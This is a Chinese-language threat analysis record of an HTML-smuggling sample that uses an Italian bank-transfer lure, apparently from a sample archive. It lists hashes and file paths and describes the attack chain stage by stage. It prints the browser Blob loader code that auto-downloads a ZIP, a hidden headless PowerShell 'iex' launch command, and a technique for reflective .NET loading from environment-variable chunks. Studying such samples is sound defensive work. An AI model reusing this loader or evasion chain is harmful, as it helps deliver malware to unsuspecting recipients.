# [sample] WebHTM_HTMLSmuggling_2026Jun_ItalianBonificoZip_2dee3209（2026-06 意大利语银行转账回单 HTML 走私前端 Blob 拼装下载 ZIP 触发 687 环境变量无文件加载 .NET 木马实样）

* **攻击类型**：其他用户行为诱骗 · HTML 走私投递恶意脚本压缩包（前端 Blob 合成自动下载 + 手动兜底按钮 + JScript 分片写入 687 个环境变量 + 无文件反射加载 .NET 载荷）
* **活跃时间与地区**：2026-06-22 首次捕获（MalwareBazaar，原始交付文件名 `Bonifico_Bancario.htm`） · 面向意大利语商业/银行汇款受众；原档案未披露具体受害规模、感染量与涉案金额
* **涉事软件与样本**：
  * **诱饵载体与内嵌多层载荷**：
    * 一阶段 HTML 走私页：`Bonifico_Bancario.htm`（体积 `308,236` 字节，页面标题 `Document Download`，`<html lang="en">`，含占位背景图引用 `hxxps://example[.]com/image[.]jpg`，SHA-256 `2dee3209d21d07503a3a8047332a3e515b18b8ad5c262bbae40965d4702336b4`；加密归档 SHA-256 `32db59da84b0b0245e4667282f7d1be72d4aa2d684fac2ded498009c806c4a62`）
    * 二阶段内存拼装 ZIP：`Bonifico Bancario.zip`（解码后体积 `229,256` 字节，SHA-256 `6c4d0cc51d3dfd00a01ef7504c993b475b5c081ee21b1f98be9e5404f35716e8`）
    * 三阶段 JScript 投放器：`Bonifico Bancario.js`（UTF-16LE 编码，体积 `1,535,120` 字节，伪装注释 `ConfigManager v4.1.4 / @author Nakamura Ren`，SHA-256 `7122d9c3a7cca9754cdab80ea7c79856234a735cf744262bbe28708150153a0a`）
    * 四阶段无文件反射载荷：内存解密出的 .NET PE 程序集（伪装原文件名 `v7919_v5517.exe` / `v6841.exe`，体积 `340,992` 字节，SHA-256 `5a3ea54fb35fb0718b70b250db3e2f0e00725631305e5917827188f62d30de8e`）
  * **恶意家族**：`HTML-Smuggling-IT`
  * **SHA-256**：`2dee3209d21d07503a3a8047332a3e515b18b8ad5c262bbae40965d4702336b4`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/HTML-Smuggling-IT_2dee3209d21d_2dee3209d21d07503a3a8047332a3e515b18b8ad5c262bbae40965d4702336b4.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/HTML-Smuggling-IT_2dee3209d21d0750.htm`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：伪造银行汇款回单 HTML 附件本地打开并展示准备界面

* **行为序列与强迫交互**：
  1. 攻击者以意大利语“银行转账回单（Bonifico Bancario）”名义向目标投递 `Bonifico_Bancario.htm` 附件，因邮件外层仅为常规 HTML 文本且内部使用前端本地合成技术，网络邮件网关无法直接观测到压缩包附件。
  2. 受害者在本地浏览器打开该 `.htm` 文件后，页面中央渲染半透明磨砂卡片（`backdrop-filter: blur(4px)`），以意大利语告知用户文档正在准备中并给出蓝色「手动下载」按钮，同时不包含任何密码输入框或登录表单。
* **真实诱骗原话 / 界面文案**：

> **【意大利语银行转账回单 HTML 走私页面界面文案（实样源码实测）】**
> * `"Document Download"`（英语，网页 `<title>` 标签：“文档下载”）
> * `"Il documento è in fase di preparazione...."`（意大利语，页面主提示标题：“文件正在准备中……”）
> * `"Scarica manualmente"`（意大利语，下载兜底按钮：“手动下载”）

#### 阶段 2：浏览器端 Blob 自动拼装并落盘 `Bonifico Bancario.zip`

* **行为序列与强迫交互**：
  1. 页面在 `DOMContentLoaded` 事件触发后立即自动调用 `startDownload()`，通过 `window.atob` 与 `Uint8Array` 将硬编码在 `FILE_DATA` 常量中的 Base64 字符串解码为 `229,256` 字节二进制流，并使用 `new Blob([bytes], {type: "application/octet-stream"})` 与 `URL.createObjectURL` 创建本地对象链接。
  2. 脚本动态生成隐藏 `<a download="Bonifico Bancario.zip">` 节点并程序化模拟点击，将恶意压缩包直接写入下载目录，随后在 `1,000` 毫秒后调用 `URL.revokeObjectURL` 销毁临时对象 URL；若浏览器拦截自动下载，用户点击界面上的「Scarica manualmente」按钮同样触发落盘。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增弹窗话术（沿用阶段 1 的准备提示与手动下载按钮）。

#### 阶段 3：诱导解压并双击运行伪装 JScript 脚本 `Bonifico Bancario.js`

* **行为序列与强迫交互**：
  1. 受害者打开下载目录中的 `Bonifico Bancario.zip`，将其视为银行汇款回单并双击运行压缩包内唯一的 `Bonifico Bancario.js`（大小 `1,535,120` 字节），交由 Windows Script Host（`wscript.exe`）解析执行。
  2. 该 JScript 首部伪装为日本开发者署名的开源配置管理库注释（`ConfigManager v4.1.4` / `@author Nakamura Ren`），并在代码中穿插大量看似正常的工程调试注释（如 `// NOTE: throttle session context`、`// FIXME: register configuration data`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段针对用户的界面提示（由系统脚本宿主静默运行）。

#### 阶段 4：拆分写入 687 个进程环境变量并无文件反射加载 .NET 载荷

* **行为序列与强迫交互**：
  1. `Bonifico Bancario.js` 通过位移字符数组还原并实例化 `WScript.Shell` 与 `Environment("Process")`，将编码后的二阶段 PE 字节切分存入 **687 个**随机命名的进程环境变量（`v704["v1"]` 至 `v704["v687"]`），再使用 23 字节模减密钥数组 `v707` 还原出长达 `14,865` 字符的 PowerShell 装载脚本写入 `$env:yAPFjXy3mt`。
  2. 随后 `Bonifico Bancario.js` 反向遍历 `v712`（减去偏移 `199`）解码出启动命令行并调用 `v689.Run(v714, 0, false)` 无窗口拉起 `conhost.exe --headless powershell.exe -w H -nOP -NOnI -Command "iex $env:yAPFjXy3mt"`；PowerShell 脚本将 687 个环境变量拼接后按自定义 16 字符字母表 `'RcQtbACmDZ3IWYky'` 还原为 `340,992` 字节 .NET 程序集，直接在内存中执行 `[Reflection.Assembly]::Load($HGPLbN).EntryPoint.Invoke(...)` 实现无文件落地驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **HTML Smuggling 双触发链与占位背景残留**：
  * 页面通过以下明文 Blob 逻辑实现浏览器本地合成投递，且 CSS 中保留了未替换的模板背景占位路径 `url("https://example.com/image.jpg")`：
  ```javascript
  const FILE_NAME = "Bonifico Bancario.zip";
  const FILE_DATA = "UEsDBBQAAAAIALFk1lxMEwhq/n4DAJBsFwAUAAAAQm9uaWZpY28gQmFuY...";
  function createFileBlob(base64String) {
      const decoded = window.atob(base64String);
      const bytes = new Uint8Array(decoded.length);
      for (let i = 0; i < decoded.length; i++) bytes[i] = decoded.charCodeAt(i);
      return new Blob([bytes], { type: "application/octet-stream" });
  }
  document.getElementById("downloadButton").addEventListener("click", startDownload);
  document.addEventListener("DOMContentLoaded", startDownload);
  ```
* **WSH 进程环境变量分片走私与无头终端执行**：
  * `Bonifico Bancario.js` 采用 `UTF-16LE` 编码膨胀体积至 `1.53 MB`，避开直接传递超长命令行参数引发的命令行截断与行为审计：
    * 通过 `v688` 经字符数组偏移 `+100` / `+43` / `+109` 动态拼接 `"WScript.Shell"`、`"Environment"`、`"Process"`，在父进程环境块中预先注入 687 个片段变量及引导变量 `yAPFjXy3mt`；
    * 反向循环 `v712` 解码得 `conhost.exe --headless powershell.exe -w H -nOP -NOnI -Command "iex $env:yAPFjXy3mt"`，实现父进程退出前向子进程隐蔽传递完整加载器与 .NET 载荷；
    * 内存拼接出的 .NET 程序集内含大量随机英文词汇伪装字符串（如 `"merchant@missile.io"`、`VS_VERSION_INFO` 伪装名 `v7919_v5517.exe`，版本时间戳 `2026-08-11 23:07:50`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇为基于原档案与本地实样静态解包还原的逆向分析档案）
* **真实下载样本**：
  * 本地样本总库原始归档（SHA-256：`2dee3209d21d07503a3a8047332a3e515b18b8ad5c262bbae40965d4702336b4`；加密归档 SHA-256：`32db59da84b0b0245e4667282f7d1be72d4aa2d684fac2ded498009c806c4a62`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/HTML-Smuggling-IT_2dee3209d21d_2dee3209d21d07503a3a8047332a3e515b18b8ad5c262bbae40965d4702336b4.zip`
  * 本地样本总库解包载荷：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/HTML-Smuggling-IT_2dee3209d21d0750.htm`
